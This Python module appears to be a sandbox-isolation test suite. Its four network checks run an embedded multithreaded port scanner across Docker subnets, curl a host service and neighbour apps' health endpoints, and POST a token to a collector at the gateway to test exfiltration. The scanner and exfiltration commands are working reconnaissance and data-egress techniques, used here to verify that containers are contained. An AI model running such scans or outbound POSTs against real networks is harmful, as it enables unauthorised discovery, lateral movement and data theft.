"""Network attacks: discovery, host service, lateral move, exfiltration."""
from __future__ import annotations

import json
import time

from context import APP_PORTS, AttackContext

CATEGORY = "NET"

_SCAN = r'''
import json, socket
from concurrent.futures import ThreadPoolExecutor

def gateway():
    try:
        for line in open("/proc/net/route"):
            f = line.split()
            if len(f) >= 3 and f[1] == "00000000":
                return socket.inet_ntoa(bytes.fromhex(f[2])[::-1])
    except OSError:
        pass
    return None

def own_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("172.17.0.1", 53))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except OSError:
        try:
            return socket.gethostbyname(socket.gethostname())
        except OSError:
            return "127.0.0.1"

ports = __PORTS__
gw = gateway()
me = own_ip()
hosts = set()
if gw:
    hosts.add(gw)
for base in ("172.17.0.", "172.16.1.", "172.16.2.", "172.16.3."):
    for i in range(1, 6):
        hosts.add(base + str(i))
prefix = me.rsplit(".", 1)[0] + "."
for i in range(1, 13):
    hosts.add(prefix + str(i))
hosts.discard(me)

def probe(job):
    host, port = job
    s = socket.socket()
    s.settimeout(0.25)
    try:
        if s.connect_ex((host, port)) == 0:
            return "%s:%d" % (host, port)
    finally:
        s.close()
    return None

jobs = [(h, p) for h in sorted(hosts) for p in ports]
with ThreadPoolExecutor(max_workers=64) as pool:
    open_ports = [r for r in pool.map(probe, jobs) if r]
print(json.dumps({"self": me, "gateway": gw, "open": open_ports}))
'''


def _scan(ctx: AttackContext, ports: list[int]) -> dict:
    code = _SCAN.replace("__PORTS__", repr(ports))
    result = ctx.exec_python(code, timeout=45)
    try:
        return json.loads(result.stdout.strip().splitlines()[-1])
    except (ValueError, IndexError):
        return {"self": "", "gateway": None, "open": [], "error": result.output[-300:]}


def net_01(ctx: AttackContext) -> dict:
    started = time.monotonic()
    info = _scan(ctx, [8001, 8002, 8003, 9000, 9100, 22, 80])
    open_ports = info.get("open", [])
    succeeded = len(open_ports) > 0
    evidence = (
        f"{len(open_ports)} reachable service(s), e.g. {open_ports[:3]}" if succeeded
        else "no neighbour or host service discovered"
    )
    return ctx.report("NET-01", CATEGORY, succeeded, evidence, info, started)


def net_02(ctx: AttackContext) -> dict:
    started = time.monotonic()
    token = ctx.canaries.get("host_service", "")
    info = _scan(ctx, [9000])
    gateway = info.get("gateway") or "172.17.0.1"
    result = ctx.exec(f"curl -s -m 5 http://{gateway}:9000/ 2>/dev/null", timeout=15)
    if not token:
        succeeded = None
        evidence = "host service canary not provisioned"
    else:
        succeeded = token in result.output
        evidence = (
            f"host service canary received from {gateway}:9000" if succeeded
            else "host service not reachable"
        )
    return ctx.report("NET-02", CATEGORY, succeeded, evidence,
                      {"gateway": gateway, "response": result.output[-300:]}, started)


def net_03(ctx: AttackContext) -> dict:
    started = time.monotonic()
    own_port = APP_PORTS.get(ctx.app_name)
    info = _scan(ctx, [8001, 8002, 8003])
    self_ip = info.get("self", "")
    reached = []
    for entry in info.get("open", []):
        host, _, port = entry.rpartition(":")
        if port == str(own_port) and host == self_ip:
            continue
        if port not in {"8001", "8002", "8003"}:
            continue
        probe = ctx.exec(f"curl -s -m 3 http://{host}:{port}/health 2>/dev/null", timeout=10)
        if '"ok"' in probe.output:
            reached.append(entry)
    succeeded = len(reached) > 0
    evidence = (
        f"neighbour application reached: {reached[0]}" if succeeded
        else "no neighbour application reachable"
    )
    return ctx.report("NET-03", CATEGORY, succeeded, evidence,
                      {"self": self_ip, "reached": reached, "open": info.get("open", [])}, started)


def net_04(ctx: AttackContext) -> dict:
    started = time.monotonic()
    info = _scan(ctx, [9100])
    gateway = info.get("gateway") or "172.17.0.1"
    token = f"EXFIL-{int(time.time())}"
    payload = json.dumps({"source": ctx.app_name, "token": token})
    result = ctx.exec(
        f"curl -s -m 5 -X POST -H 'Content-Type: application/json' "
        f"-d '{payload}' http://{gateway}:9100/collect 2>/dev/null",
        timeout=15,
    )
    succeeded = token in result.output
    evidence = (
        f"collector acknowledged token via {gateway}:9100" if succeeded
        else "outbound connection to collector blocked or refused"
    )
    return ctx.report("NET-04", CATEGORY, succeeded, evidence,
                      {"gateway": gateway, "response": result.output[-300:]}, started)


TESTS = {
    "NET-01": net_01,
    "NET-02": net_02,
    "NET-03": net_03,
    "NET-04": net_04,
}
